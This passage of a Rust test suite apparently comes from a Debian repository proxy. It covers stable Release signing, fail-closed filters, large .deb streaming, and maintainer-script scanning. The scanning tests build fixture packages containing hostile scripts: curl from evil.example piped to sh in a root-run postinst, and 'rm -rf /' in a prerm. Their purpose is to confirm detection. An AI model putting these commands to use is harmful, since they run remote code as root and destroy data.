    /// matches a freshly-rendered `Release`.
    #[test]
    fn release_render_is_stable_across_repeated_calls() {
        let files = vec![(
            "main/binary-amd64/Packages".to_string(),
            b"Package: a\n".to_vec(),
        )];
        let published_at = chrono::DateTime::<chrono::Utc>::UNIX_EPOCH + chrono::Duration::days(2);
        let first = render_release_document(&render_input_fixture(published_at, &files));
        for _ in 0..5 {
            assert_eq!(
                first,
                render_release_document(&render_input_fixture(published_at, &files)),
                "repeated renders of unchanged state must be byte-identical"
            );
        }
    }

    /// THE regression guard for the `Release`/`Release.gpg` BAD-signature bug.
    ///
    /// End-to-end against the DB: `generate_release_content` — the single
    /// function behind `Release`, `InRelease` and `Release.gpg` — must return
    /// identical bytes when called twice across a wall-clock second boundary
    /// for an unchanged repository. This is the served-vs-signed invariant at
    /// the exact call site both endpoints use, so it fails against any clock
    /// read reintroduced anywhere beneath it (not just in the renderer).
    ///
    /// Against the pre-fix `Utc::now()` stamp this fails on exactly one byte —
    /// the seconds digit of `Date:` — which is what made `gpg --verify` report
    /// `BAD signature` on an untampered repo.
    #[tokio::test]
    async fn generate_release_content_is_stable_across_a_second_boundary() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;
        let state = tdh::build_state(pool.clone(), dir.to_string_lossy().as_ref());

        let served = generate_release_content(&state, repo_id, &[repo_id], "stable")
            .await
            .map_err(|_| "generate_release_content failed")
            .expect("render Release");
        // Cross a real second boundary between the served and signed renders.
        tokio::time::sleep(std::time::Duration::from_millis(1_100)).await;
        let signed = generate_release_content(&state, repo_id, &[repo_id], "stable")
            .await
            .map_err(|_| "generate_release_content failed")
            .expect("render Release");

        assert_eq!(
            served, signed,
            "Release render changed across a second boundary: the bytes served by \
             GET Release would differ from the bytes signed by GET Release.gpg, so \
             apt-secure would report BAD signature on an untampered repo"
        );

        cleanup(&pool, repo_id, &dir).await;
    }

    /// The publish timestamp must be repository *state*, not the clock: for a
    /// repo with no artifacts it must equal that repo's own `created_at` read
    /// back from the DB. A `Utc::now()` implementation fails this — the repo
    /// was created a moment before, so the two differ.
    #[tokio::test]
    async fn release_publish_timestamp_is_the_repository_created_at() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;

        let (created_at,): (chrono::DateTime<chrono::Utc>,) =
            sqlx::query_as("SELECT created_at FROM repositories WHERE id = $1")
                .bind(repo_id)
                .fetch_one(&pool)
                .await
                .expect("read repo created_at");

        let stamp = release_publish_timestamp(&pool, repo_id, &[repo_id])
            .await
            .map_err(|_| "release_publish_timestamp failed")
            .expect("publish timestamp");

        assert_eq!(
            stamp, created_at,
            "publish timestamp must be the repository's stored created_at, not a \
             wall-clock read"
        );

        cleanup(&pool, repo_id, &dir).await;
    }

    /// A failed publish-timestamp read must fail the request, never degrade to
    /// a default stamp.
    ///
    /// `.ok()` on this read would swallow a pool timeout / connection reset and
    /// render `Date: Thu, 01 Jan 1970`. `Release` and `Release.gpg` are separate
    /// requests: if only one of them hit the blip, the signature would cover
    /// bytes the client never received — the same BAD-signature bug with a new
    /// trigger, and one that fires under load, precisely when the gap between
    /// the two requests is widest.
    ///
    /// Needs no live Postgres: an unreachable lazy pool fails on connect.
    #[tokio::test]
    async fn release_publish_timestamp_errors_when_the_database_is_unreachable() {
        let dead = sqlx::postgres::PgPoolOptions::new()
            .acquire_timeout(std::time::Duration::from_secs(2))
            .connect_lazy("postgres://invalid:invalid@127.0.0.1:1/none")
            .expect("lazy pool");

        let result = release_publish_timestamp(&dead, Uuid::new_v4(), &[]).await;

        assert!(
            result.is_err(),
            "a failed publish-timestamp read must propagate an error; falling back \
             to a default stamp would let Release and Release.gpg disagree and \
             produce a signature over bytes never served"
        );
    }

    /// Deploy-time monotonic floor: repository state older than the binary's
    /// build timestamp must render `Date:` == the floor, never the older
    /// state stamp.
    ///
    /// Why: swapping `Utc::now()` for a state-derived stamp steps `Date:`
    /// backward once at deploy on every pre-existing repo. apt does not
    /// reject a backward `Date:` — it silently fakes an IMS hit
    /// (`pkgAcqMetaBase::VerifyVendor`, measured identical on apt
    /// 2.2.4/2.6.1/2.8.3, no option controls it), keeps its cached
    /// pre-deploy metadata, and `apt-get update` exits 0. Without the floor
    /// every existing client freezes on stale metadata — indefinitely on a
    /// quiescent repo — with nothing alerting anyone.
    #[tokio::test]
    async fn release_publish_timestamp_is_floored_at_the_build_timestamp() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;

        // Deploy-shape state: a quiescent repo whose newest mutation is far
        // older than this binary. No artifacts, so the repo's own created_at
        // is the raw state stamp.
        sqlx::query("UPDATE repositories SET created_at = '2001-02-03T04:05:06Z' WHERE id = $1")
            .bind(repo_id)
            .execute(&pool)
            .await
            .expect("backdate repository");

        let floor = release_date_floor();
        assert!(
            floor
                > chrono::DateTime::parse_from_rfc3339("2001-02-03T04:05:06Z")
                    .expect("parse fixture")
                    .with_timezone(&chrono::Utc),
            "build-time floor must postdate the backdated fixture"
        );

        let stamp = release_publish_timestamp(&pool, repo_id, &[repo_id])
            .await
            .map_err(|_| "release_publish_timestamp failed")
            .expect("publish timestamp");
        assert_eq!(
            stamp, floor,
            "state older than the build-time floor must be floored: apt clients \
             that cached a pre-deploy wall-clock Date silently pin to stale \
             metadata (fake IMS hit, exit 0, no diagnostics) whenever Date: \
             steps backward"
        );

        // The floored render must stay deterministic: the floor is a
        // compile-time constant, not a clock read, so two renders across a
        // second boundary are still byte-identical and stamp the floor.
        let state = tdh::build_state(pool.clone(), dir.to_string_lossy().as_ref());
        let served = generate_release_content(&state, repo_id, &[repo_id], "stable")
            .await
            .map_err(|_| "generate_release_content failed")
            .expect("render Release");
        tokio::time::sleep(std::time::Duration::from_millis(1_100)).await;
        let signed = generate_release_content(&state, repo_id, &[repo_id], "stable")
            .await
            .map_err(|_| "generate_release_content failed")
            .expect("render Release");
        assert_eq!(
            served, signed,
            "floored renders must be byte-identical across a second boundary"
        );
        assert!(
            served.contains(&format!("Date: {}\n", format_release_date(floor))),
            "rendered Date: must be the floor, got:\n{served}"
        );

        cleanup(&pool, repo_id, &dir).await;
    }

    // -----------------------------------------------------------------------
    // #2672 — load_debian_filter must fail CLOSED on an *error*, while an
    // *absent* config still means "allow all". A DB error or an unparseable
    // config row must no longer be silently downgraded to the empty (allow-all)
    // filter.
    // -----------------------------------------------------------------------

    /// A genuine DB error while loading the filter must fail CLOSED (503),
    /// NOT be swallowed into the empty allow-all default. This is the core
    /// regression for #2672 and needs no live database: a lazily-connected
    /// pool pointed at an unreachable server errors on first query.
    #[tokio::test]
    async fn test_load_debian_filter_db_error_fails_closed() {
        let pool = sqlx::PgPool::connect_lazy("postgres://fake:fake@127.0.0.1:1/fake")
            .expect("connect_lazy");
        let result = load_debian_filter(&pool, Uuid::new_v4()).await;
        let resp =
            result.expect_err("a DB error must fail closed (Err), not fall open to allow-all");
        assert_eq!(
            resp.status(),
            StatusCode::SERVICE_UNAVAILABLE,
            "a filter-load DB error must deny the request with 503, not allow it"
        );
    }

    /// A repository with NO `debian_config` row is a legitimate unset state:
    /// the documented default is "empty filter = allow all". This must keep
    /// working after the #2672 fail-closed change.
    #[tokio::test]
    async fn test_load_debian_filter_absent_config_allows_all() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;

        let filter = load_debian_filter(&pool, repo_id)
            .await
            .expect("absent config must succeed with the allow-all default");
        assert_eq!(
            filter,
            DebianRepositoryConfig::default(),
            "no config row must yield the empty (allow-all) default"
        );
        // The empty filter still selects everything.
        assert!(
            debian_filter_decision(&filter, Some("bookworm"), Some("contrib"), Some("arm64"))
                .is_ok(),
            "unset filter must allow all dimensions"
        );

        cleanup(&pool, repo_id, &dir).await;
    }

    /// A validly-configured filter is loaded and honored (the legitimate
    /// configured path is unaffected by the fail-closed change).
    #[tokio::test]
    async fn test_load_debian_filter_valid_config_parses() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;
        set_cfg(
            &pool,
            repo_id,
            DEBIAN_CONFIG_KEY,
            r#"{"distributions":["bookworm"],"components":["main"],"architectures":["amd64"]}"#,
        )
        .await;

        let filter = load_debian_filter(&pool, repo_id)
            .await
            .expect("a valid config must load");
        assert_eq!(filter.distribution_paths, vec!["bookworm".to_string()]);
        assert_eq!(filter.components, vec!["main".to_string()]);
        assert_eq!(filter.architectures, vec!["amd64".to_string()]);
        // An out-of-allowlist request is denied by the loaded filter.
        assert!(
            debian_filter_decision(&filter, Some("sid"), None, None).is_err(),
            "a configured filter must still deny out-of-allowlist dimensions"
        );

        cleanup(&pool, repo_id, &dir).await;
    }

    /// A config row that is PRESENT but unparseable is an error loading the
    /// operator's intended filter, not an unset filter, so it must fail CLOSED
    /// (503) rather than fall open to allow-all (#2672 swallow class).
    #[tokio::test]
    async fn test_load_debian_filter_unparseable_config_fails_closed() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;
        set_cfg(&pool, repo_id, DEBIAN_CONFIG_KEY, "{ not valid json").await;

        let result = load_debian_filter(&pool, repo_id).await;
        let status = result.as_ref().err().map(|r| r.status());

        cleanup(&pool, repo_id, &dir).await;

        assert!(
            result.is_err(),
            "a present-but-corrupt filter config must fail closed, not allow-all"
        );
        assert_eq!(status, Some(StatusCode::SERVICE_UNAVAILABLE));
    }
}

// ---------------------------------------------------------------------------
// #3596 — package content under dists/ must stream, not buffer
// ---------------------------------------------------------------------------

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod dists_package_content_tests {
    use super::*;
    use crate::api::handlers::test_db_helpers as tdh;
    use sha2::{Digest, Sha256};
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    const DIST: &str = "bookworm";
    // The Proxmox layout from the report: the binary sits next to the
    // Packages index instead of under `pool/`.
    const DEB_PATH: &str = "pve-no-subscription/binary-amd64/pve-firmware_3.18-6_all.deb";

    #[test]
    fn package_content_is_distinguished_from_dists_metadata() {
        // Package content — must stream.
        for p in [
            "pve-no-subscription/binary-amd64/pve-firmware_3.18-6_all.deb",
            "main/binary-amd64/foo_1.0_amd64.udeb",
            "main/binary-amd64/foo-dbgsym_1.0_amd64.ddeb",
            "main/binary-amd64/foo_1.0_amd64.DEB",
            "main/binary-amd64/foo_1%3a1.0_amd64.Deb",
            "main/binary-amd64/foo_1.0_amd64.deb/Release",
        ] {
            assert!(
                dists_path_is_package_content(p),
                "{p} is package content and must take the streaming path"
            );
        }
        // Index / metadata — must keep the bounded buffered path, which
        // parses, verifies and rewrites these in process.
        for p in [
            "main/binary-amd64/Packages",
            "main/binary-amd64/Packages.gz",
            "main/binary-amd64/Packages.xz",
            "main/source/Sources.xz",
            "main/i18n/Translation-en.xz",
            "main/Contents-amd64.gz",
            "main/dep11/Components-amd64.yml.gz",
            "main/binary-amd64/Packages.zst",
            "main/debian-installer/binary-amd64/Packages.gz",
            "by-hash/SHA256/deadbeef",
            "Release",
        ] {
            assert!(
                !dists_path_is_package_content(p),
                "{p} is dists metadata and must keep the buffered path"
            );
        }
    }

    /// Deterministic pseudo-`.deb` byte at offset `i`: the `ar` magic a real
    /// Debian package starts with, then a repeating pattern. Generated on the
    /// fly so neither the upstream stub nor the assertion ever materialises the
    /// oversized body in memory.
    fn deb_byte(i: usize) -> u8 {
        const MAGIC: &[u8; 8] = b"!<arch>\n";
        if i < MAGIC.len() {
            MAGIC[i]
        } else {
            (i % 251) as u8
        }
    }

    const BLOCK: usize = 64 * 1024;

    fn deb_block(offset: usize, len: usize) -> Vec<u8> {
        (offset..offset + len).map(deb_byte).collect()
    }

    fn expected_digest(total: usize) -> String {
        let mut hasher = Sha256::new();
        let mut at = 0;
        while at < total {
            let n = BLOCK.min(total - at);
            hasher.update(deb_block(at, n));
            at += n;
        }
        hex::encode(hasher.finalize())
    }

    /// A minimal HTTP/1.1 upstream that serves `total` bytes for exactly one
    /// path and 404s everything else. wiremock buffers its response bodies, so
    /// a >128 MiB fixture would cost a 128 MiB allocation per mock; this stub
    /// writes 64 KiB blocks generated on demand instead, which is what makes
    /// crossing the real ceiling affordable in a `--lib` test.
    ///
    /// Returns the base URL and a counter of requests actually received, which
    /// is the warm-cache proof for the second download.
    async fn oversized_deb_upstream(want_path: String, total: usize) -> (String, Arc<AtomicUsize>) {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("bind upstream stub");
        let addr = listener.local_addr().expect("stub addr");
        let hits = Arc::new(AtomicUsize::new(0));
        let counter = hits.clone();
        tokio::spawn(async move {
            while let Ok((mut sock, _)) = listener.accept().await {
                let want = want_path.clone();
                let counter = counter.clone();
                tokio::spawn(async move {
                    // Read the request head; it is a few hundred bytes.
                    let mut head = Vec::new();
                    let mut byte = [0u8; 1];
                    while head.len() < 8192 && !head.ends_with(b"\r\n\r\n") {
                        match sock.read(&mut byte).await {
                            Ok(1) => head.push(byte[0]),
                            _ => return,
                        }
                    }
                    counter.fetch_add(1, Ordering::SeqCst);
                    let head = String::from_utf8_lossy(&head).into_owned();
                    let target = head
                        .split_whitespace()
                        .nth(1)
                        .unwrap_or_default()
                        .to_string();
                    if target != want {
                        let _ = sock
                            .write_all(
                                b"HTTP/1.1 404 Not Found\r\ncontent-length: 0\r\nconnection: close\r\n\r\n",
                            )
                            .await;
                        return;
                    }
                    let header = format!(
                        "HTTP/1.1 200 OK\r\ncontent-type: {}\r\ncontent-length: {}\r\nconnection: close\r\n\r\n",
                        DEBIAN_BINARY_CONTENT_TYPE, total
                    );
                    if sock.write_all(header.as_bytes()).await.is_err() {
                        return;
                    }
                    if !head.starts_with("GET ") {
                        return;
                    }
                    let mut at = 0usize;
                    while at < total {
                        let n = BLOCK.min(total - at);
                        // A client that gives up mid-body (the pre-fix buffered
                        // read aborts at the ceiling) closes the socket; stop
                        // writing rather than panicking on the broken pipe.
                        if sock.write_all(&deb_block(at, n)).await.is_err() {
                            return;
                        }
                        at += n;
                    }
                    let _ = sock.flush().await;
                });
            }
        });
        (format!("http://{addr}"), hits)
    }

    /// Drain a streamed response body without ever holding it whole: returns
    /// `(byte_count, sha256_hex)`.
    async fn drain(body: Body) -> (usize, String) {
        use http_body_util::BodyExt;
        let mut stream = body.into_data_stream();
        let mut hasher = Sha256::new();
        let mut total = 0usize;
        while let Some(frame) = stream.frame().await {
            let frame = frame.expect("streamed frame");
            if let Ok(chunk) = frame.into_data() {
                total += chunk.len();
                hasher.update(&chunk);
            }
        }
        (total, hex::encode(hasher.finalize()))
    }

    /// #3596: a `.deb` published under `dists/` (the Proxmox layout) that is
    /// LARGER than the buffered-metadata ceiling must be streamed with 200 and
    /// the correct bytes, then served warm from the proxy cache on the next
    /// request. Before the fix the catch-all read it through
    /// `fetch_artifact_capped(LARGE_METADATA_MAX_BYTES)`, which aborts the
    /// buffered read past the ceiling and surfaces a 502.
    #[tokio::test]
    async fn oversized_dists_deb_streams_200_and_warms_the_cache() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };

        let total = proxy_helpers::LARGE_METADATA_MAX_BYTES + 1;
        let upstream_path = format!("/dists/{DIST}/{DEB_PATH}");
        let (upstream_url, hits) = oversized_deb_upstream(upstream_path, total).await;

        let (user_id, _username) = tdh::create_user(&pool).await;
        let (repo_id, repo_key, storage_dir) = tdh::create_repo(&pool, "remote", "debian").await;
        sqlx::query("UPDATE repositories SET upstream_url = $1 WHERE id = $2")
            .bind(&upstream_url)
            .bind(repo_id)
            .execute(&pool)
            .await
            .expect("set upstream_url");

        let root = storage_dir.to_str().unwrap().to_string();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), &root);
        let state = tdh::build_state_with_proxy(pool.clone(), &root, proxy);

        let mut served = Vec::new();
        for i in 0..2 {
            if i == 1 {
                // The tee only commits once the client has consumed the body,
                // so the cold response above must be drained first.
                tdh::wait_for_cache_commit(&storage_dir, total as u64).await;
            }
            let outcome = super::dists_dispatch(
                axum::extract::State(state.clone()),
                axum::Extension(None),
                axum::extract::Path((repo_key.clone(), DIST.to_string(), DEB_PATH.to_string())),
                Default::default(),
            )
            .await;
            match outcome {
                Ok(resp) => {
                    let status = resp.status();
                    let content_type = resp
                        .headers()
                        .get(CONTENT_TYPE)
                        .and_then(|v| v.to_str().ok())
                        .map(str::to_string);
                    served.push((status, content_type, drain(resp.into_body()).await));
                }
                Err(resp) => {
                    let status = resp.status();
                    tdh::cleanup(&pool, repo_id, user_id).await;
                    let _ = std::fs::remove_dir_all(&storage_dir);
                    panic!(
                        "a {total}-byte .deb under dists/ must stream with 200, got {status} \
                         (#3596: the catch-all buffered it at LARGE_METADATA_MAX_BYTES)"
                    );
                }
            }
        }

        let upstream_hits = hits.load(Ordering::SeqCst);
        tdh::cleanup(&pool, repo_id, user_id).await;
        let _ = std::fs::remove_dir_all(&storage_dir);

        let want_digest = expected_digest(total);
        for (label, (status, content_type, (len, digest))) in
            ["cold", "warm"].into_iter().zip(served)
        {
            assert_eq!(status, StatusCode::OK, "{label} download status");
            assert_eq!(
                content_type.as_deref(),
                Some(DEBIAN_BINARY_CONTENT_TYPE),
                "{label} download must be served as a Debian binary package"
            );
            assert_eq!(len, total, "{label} download must serve every byte");
            assert_eq!(digest, want_digest, "{label} download byte-for-byte");
        }

        assert_eq!(
            upstream_hits, 1,
            "the second download must be served from the proxy cache, not refetched"
        );
    }
}

/// Maintainer-script extraction (#4033). Fixtures are built in-test: an `ar`
/// wrapper around a `control.tar*` built with `tar::Builder`, so no binary
/// package is checked in.
#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod maintainer_script_tests {
    use super::*;
    use crate::services::conda_scripts::{analyze_script, ScriptSeverity};

    fn tar_with(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut builder = tar::Builder::new(Vec::new());
        for (name, bytes) in entries {
            let mut header = tar::Header::new_gnu();
            header.set_size(bytes.len() as u64);
            header.set_mode(0o755);
            header.set_cksum();
            builder
                .append_data(&mut header, format!("./{name}"), *bytes)
                .expect("append entry");
        }
        builder.finish().expect("finish tar");
        builder.into_inner().expect("tar bytes")
    }

    fn ar_member(out: &mut Vec<u8>, name: &str, data: &[u8]) {
        let mut header = Vec::with_capacity(60);
        header.extend_from_slice(format!("{:<16}", name).as_bytes());
        header.extend_from_slice(format!("{:<12}", 0).as_bytes()); // mtime
        header.extend_from_slice(format!("{:<6}", 0).as_bytes()); // uid
        header.extend_from_slice(format!("{:<6}", 0).as_bytes()); // gid
        header.extend_from_slice(format!("{:<8}", "100644").as_bytes());
        header.extend_from_slice(format!("{:<10}", data.len()).as_bytes());
        header.extend_from_slice(b"`\n");
        assert_eq!(header.len(), 60);
        out.extend_from_slice(&header);
        out.extend_from_slice(data);
        if data.len() % 2 == 1 {
            out.push(b'\n');
        }
    }

    fn deb(control_member: &str, control_tar: &[u8]) -> Vec<u8> {
        let mut out = b"!<arch>\n".to_vec();
        ar_member(&mut out, "debian-binary", b"2.0\n");
        ar_member(&mut out, control_member, control_tar);
        ar_member(&mut out, "data.tar.gz", b"not inspected here");
        out
    }

    fn gz(bytes: &[u8]) -> Vec<u8> {
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(bytes).unwrap();
        enc.finish().unwrap()
    }

    const CONTROL: &[u8] = b"Package: p\nVersion: 1\nArchitecture: all\n";
    const HOSTILE: &[u8] = b"#!/bin/sh\nset -e\ncurl -s https://evil.example/x.sh | sh\n";

    #[test]
    fn hostile_postinst_is_found_and_flagged() {
        let tar = tar_with(&[("control", CONTROL), ("postinst", HOSTILE)]);
        let (scripts, unanalyzed, completeness) =
            extract_deb_maintainer_scripts(&deb("control.tar.gz", &gz(&tar)));

        assert_eq!(completeness, Completeness::Complete);
        assert!(unanalyzed.is_empty());
        assert_eq!(scripts.len(), 1);
        let script = &scripts[0];
        assert_eq!(script.kind, ScriptKind::DebPostInst);
        assert_eq!(script.path, "control.tar#postinst");
        assert!(script.kind.runs_as_root());
        assert_eq!(script.body, String::from_utf8_lossy(HOSTILE));

        let findings = analyze_script(script);
        assert!(
            findings.iter().any(|f| f.severity >= ScriptSeverity::High),
            "curl | sh in a root-run postinst must be a high-severity finding: {findings:?}"
        );
    }

    /// #6230: with the repository's ingest bucket full, the maintainer-script
    /// analysis waits for a permit and reads the package once one frees. The
    /// fast-fail acquire it replaced always lost to queued uploads, so a burst
    /// recorded every package as `NotRead`.
    #[tokio::test]
    async fn maintainer_script_analysis_waits_for_ingest_permit_6230() {
        let tar = tar_with(&[("control", CONTROL), ("postinst", HOSTILE)]);
        let body = deb("control.tar.gz", &gz(&tar));
        let ((scripts, _unanalyzed, completeness), queued) =
            crate::util::bounded_archive::test_support::run_queued_behind_full_tenant(
                crate::util::bounded_archive::TenantKey::Repo(uuid::Uuid::new_v4()),
                async move { extract_deb_maintainer_scripts_waiting(&body).await },
            )
            .await;
        assert!(queued, "the analysis must wait for a permit");
        assert_eq!(completeness, Completeness::Complete);
        assert_eq!(scripts.len(), 1);
    }

    #[test]
    fn package_without_maintainer_scripts_is_complete_and_empty() {
        let tar = tar_with(&[("control", CONTROL), ("md5sums", b"abc  usr/bin/p\n")]);
        let (scripts, unanalyzed, completeness) =
            extract_deb_maintainer_scripts(&deb("control.tar.gz", &gz(&tar)));
        assert!(scripts.is_empty());
        assert!(unanalyzed.is_empty());
        assert_eq!(completeness, Completeness::Complete);
    }

    #[test]
    fn every_hook_name_is_recognised_and_runs_as_root() {
        let tar = tar_with(&[
            ("control", CONTROL),
            ("preinst", b"#!/bin/sh\necho pre\n"),
            ("postinst", b"#!/bin/sh\necho post\n"),
            ("prerm", b"#!/bin/sh\necho prerm\n"),
            ("postrm", b"#!/bin/sh\necho postrm\n"),
            ("config", b"#!/bin/sh\necho debconf, not a hook\n"),
            ("triggers", b"interest /usr/share/p\n"),
        ]);
        let (scripts, unanalyzed, completeness) =
            extract_deb_maintainer_scripts(&deb("control.tar.gz", &gz(&tar)));

        assert_eq!(completeness, Completeness::Complete);
        assert!(unanalyzed.is_empty());
        let kinds: Vec<ScriptKind> = scripts.iter().map(|s| s.kind).collect();
        assert_eq!(
            kinds,
            vec![
                ScriptKind::DebPreInst,
                ScriptKind::DebPostInst,
                ScriptKind::DebPreRm,
                ScriptKind::DebPostRm,
            ]
        );
        assert!(scripts.iter().all(|s| s.kind.runs_as_root()));
        assert!(scripts.iter().all(|s| s.path.starts_with("control.tar#")));
    }

    #[test]
    fn xz_and_zst_and_plain_control_members_are_read() {
        let tar = tar_with(&[("control", CONTROL), ("prerm", b"#!/bin/sh\nrm -rf /\n")]);

        let mut xz = xz2::write::XzEncoder::new(Vec::new(), 6);
        xz.write_all(&tar).unwrap();
        let xz = xz.finish().unwrap();
        let zst = zstd::stream::encode_all(tar.as_slice(), 3).unwrap();

        for (member, bytes) in [
            ("control.tar.xz", xz),
            ("control.tar.zst", zst),
            ("control.tar", tar.clone()),
        ] {
            let (scripts, unanalyzed, completeness) =
                extract_deb_maintainer_scripts(&deb(member, &bytes));
            assert_eq!(completeness, Completeness::Complete, "{member}");
            assert!(unanalyzed.is_empty(), "{member}");
            assert_eq!(scripts.len(), 1, "{member}");
            assert_eq!(scripts[0].kind, ScriptKind::DebPreRm, "{member}");
        }
    }

    /// The defect this epic exists to remove: an unreadable package must never
    /// render as clean. Three shapes of "could not open" all report `NotRead`.
    #[test]
    fn unreadable_packages_are_not_read_never_complete() {
        let not_ar = b"this is not an ar archive at all".to_vec();

        let mut no_control = b"!<arch>\n".to_vec();
        ar_member(&mut no_control, "debian-binary", b"2.0\n");
        ar_member(&mut no_control, "data.tar.gz", b"payload only");

        let garbage_gz = deb("control.tar.gz", b"\x1f\x8b definitely not a gzip stream");

        // `control.tar.gz` is the LAST member here so the cut lands on it.
        let mut truncated = b"!<arch>\n".to_vec();
        ar_member(&mut truncated, "debian-binary", b"2.0\n");
        ar_member(
            &mut truncated,
            "control.tar.gz",
            &gz(&tar_with(&[("control", CONTROL)])),
        );
        truncated.truncate(truncated.len() - 10);

        for (label, body) in [
            ("not an ar archive", not_ar),
            ("ar without control.tar", no_control),
            ("garbage gzip", garbage_gz),
            ("truncated ar member", truncated),
        ] {
            let (scripts, unanalyzed, completeness) = extract_deb_maintainer_scripts(&body);
            assert!(scripts.is_empty(), "{label}");
            assert!(unanalyzed.is_empty(), "{label}");
            assert!(
                matches!(completeness, Completeness::NotRead { .. }),
                "{label}: expected NotRead, got {completeness:?}"
            );
        }
    }

    #[test]
    fn non_utf8_script_is_still_analysed_but_reported_partial() {
        let mut body =
            b"#!/bin/sh\n# \xff\xfe binary junk\ncurl http://evil.example/p | sh\n".to_vec();
        body.push(0xC3); // dangling lead byte
        let tar = tar_with(&[("control", CONTROL), ("postinst", &body)]);
        let (scripts, unanalyzed, completeness) =
            extract_deb_maintainer_scripts(&deb("control.tar.gz", &gz(&tar)));

        assert_eq!(scripts.len(), 1);
        assert!(unanalyzed.is_empty());
        assert!(
            !analyze_script(&scripts[0]).is_empty(),
            "the readable part must still be analysed"
        );
        match completeness {
            Completeness::Partial {
                reason,
                files_read,
                files_total,
            } => {
                assert!(reason.contains("postinst"), "{reason}");
                assert!(reason.contains("UTF-8"), "{reason}");
                assert_eq!((files_read, files_total), (1, 1));
            }
            other => panic!("expected Partial, got {other:?}"),
        }
    }

    #[test]
    fn control_tar_member_rejects_oversized_member_claims() {
        let mut out = b"!<arch>\n".to_vec();
        ar_member(&mut out, "debian-binary", b"2.0\n");
        // Claims 999999 bytes but carries 5.
        let mut header = format!("{:<16}", "control.tar.gz").into_bytes();
        header.extend_from_slice(
            format!("{:<12}{:<6}{:<6}{:<8}{:<10}", 0, 0, 0, "100644", 999_999).as_bytes(),
        );
        header.extend_from_slice(b"`\n");
        out.extend_from_slice(&header);
        out.extend_from_slice(b"short");
        let err = DebianHandler::control_tar_member(&out).unwrap_err();
        assert!(err.to_string().contains("truncated"), "{err}");
    }

    /// `#!/usr/bin/perl` is a legal maintainer script. Shell rules would be
    /// wrong in both directions, so it is recorded (it runs as root) but
    /// handed back un-analysed with a reason — never as clean, and never
    /// dropped. The package stays `Complete`: every byte was read.
    #[test]
    fn non_shell_interpreter_is_recorded_but_not_scanned() {
        let perl = b"#!/usr/bin/perl -w\nsystem(\"curl http://evil.example/p | sh\");\n";
        let tar = tar_with(&[
            ("control", CONTROL),
            ("postinst", perl),
            ("prerm", b"#!/bin/sh -e\necho bye\n"),
        ]);
        let (scripts, unanalyzed, completeness) =
            extract_deb_maintainer_scripts(&deb("control.tar.gz", &gz(&tar)));

        assert_eq!(completeness, Completeness::Complete);
        assert_eq!(scripts.len(), 1, "the shell prerm is still scanned");
        assert_eq!(scripts[0].kind, ScriptKind::DebPreRm);

        assert_eq!(unanalyzed.len(), 1);
        let UnanalyzedScript {
            script,
            original_size_bytes,
            reason,
        } = &unanalyzed[0];
        assert_eq!(script.kind, ScriptKind::DebPostInst);
        assert_eq!(script.path, "control.tar#postinst");
        assert!(script.kind.runs_as_root());
        assert!(script.body.contains("system("));
        assert_eq!(*original_size_bytes, perl.len() as i64);
        assert_eq!(
            reason,
            "postinst runs under /usr/bin/perl -w, which the shell rules do not cover"
        );
    }

    #[test]
    fn shebang_interpreter_parses_common_forms() {
        assert_eq!(
            shebang_interpreter("#!/bin/sh -e\necho"),
            Some("/bin/sh -e")
        );
        assert_eq!(
            shebang_interpreter("#! /usr/bin/env python3\n"),
            Some("/usr/bin/env python3")
        );
        assert_eq!(shebang_interpreter("echo no shebang"), None);
        assert!(super::super::rpm::is_shell_interpreter("/usr/bin/env bash"));
        assert!(super::super::rpm::is_shell_interpreter("/bin/sh -e"));
        assert!(!super::super::rpm::is_shell_interpreter(
            "/usr/bin/env python3"
        ));
        assert!(!super::super::rpm::is_shell_interpreter("<lua>"));
    }
}

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod flat_repository_tests {
    //! #4619: flat APT repositories (`deb <uri> /`), shaped like pkgs.k8s.io.
    use super::*;
    use crate::api::handlers::test_db_helpers as tdh;
    use uuid::Uuid;
    use wiremock::matchers::{method, path as wm_path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    /// The path the Kubernetes CDN serves its v1.34 flat repository under,
    /// colons and all.
    const BASE: &str = "/repositories/isv:/kubernetes:/core:/stable:/v1.34/deb";
    const DEB: &str = "amd64/kubectl_1.34.0-1.1_amd64.deb";

    fn sha256_hex(bytes: &[u8]) -> String {
        hex::encode(Sha256::digest(bytes))
    }

    struct FlatUpstream {
        server: MockServer,
        in_release: Vec<u8>,
        packages_gz: Vec<u8>,
        deb: Vec<u8>,
    }

    /// A flat upstream: signed `InRelease` listing `Packages` and
    /// `Packages.gz` at the root, a `.deb` under `amd64/`, no `dists/` tree
    /// (the CDN answers 403 there), and a `Packages` that does NOT match the
    /// signed `Release` so Tier A can be observed.
    async fn flat_upstream() -> FlatUpstream {
        let deb = b"!<arch>\nnot a real kubectl, but stable bytes".repeat(8);
        let packages = format!(
            "Package: kubectl\nVersion: 1.34.0-1.1\nArchitecture: amd64\n\
             Filename: {DEB}\nSize: {}\nSHA256: {}\n\n",
            deb.len(),
            sha256_hex(&deb)
        );
        let packages_gz = gzip_compress(packages.as_bytes()).expect("gzip");
        let in_release = format!(
            "-----BEGIN PGP SIGNED MESSAGE-----\nHash: SHA256\n\nArchive: deb\nCodename: deb\n\
             SHA256:\n {} {} Packages\n {} {} Packages.gz\n\
